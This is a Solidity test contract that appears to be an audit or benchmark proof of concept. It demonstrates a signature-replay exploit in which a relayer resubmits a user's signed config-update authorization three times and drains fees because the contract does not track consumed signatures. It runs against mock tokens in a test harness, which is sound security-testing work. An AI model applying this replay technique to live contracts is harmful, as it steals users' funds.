// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L06b2_r3 is ExhibitHarness {
    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1); // dust cost regime
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address relayer = makeAddr("relayer");
        _victim(alice);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup(alice);

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";

        // Alice authorizes agent creation via signature; relayer submits it once.
        bytes32 d1 = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, d1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);
        vm.prank(relayer);
        bytes32 requestID =
            blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sig1);

        // Worker picks up the deployment so config updates are permitted.
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Alice signs an update-config authorization; relayer submits it once (legitimate).
        string memory cfg = "config-v1";
        bytes32 d2 = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, d2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig2);

        uint256 before = mockToken.balanceOf(alice);

        // Malicious relayer replays the SAME signature bytes repeatedly; no consumption tracking.
        vm.prank(relayer);
        (bool ok1,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector,
                address(mockToken), pid, requestID, cfg, sig2
            )
        );
        vm.prank(relayer);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector,
                address(mockToken), pid, requestID, cfg, sig2
            )
        );
        vm.prank(relayer);
        (bool ok3,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector,
                address(mockToken), pid, requestID, cfg, sig2
            )
        );

        uint256 drained = before - mockToken.balanceOf(alice);
        _impact("replay_drained_wei", drained);
        assertTrue(ok1 && ok2 && ok3, "replays reverted");
        assertEq(drained, 3, "alice not charged once per replay");
    }
}
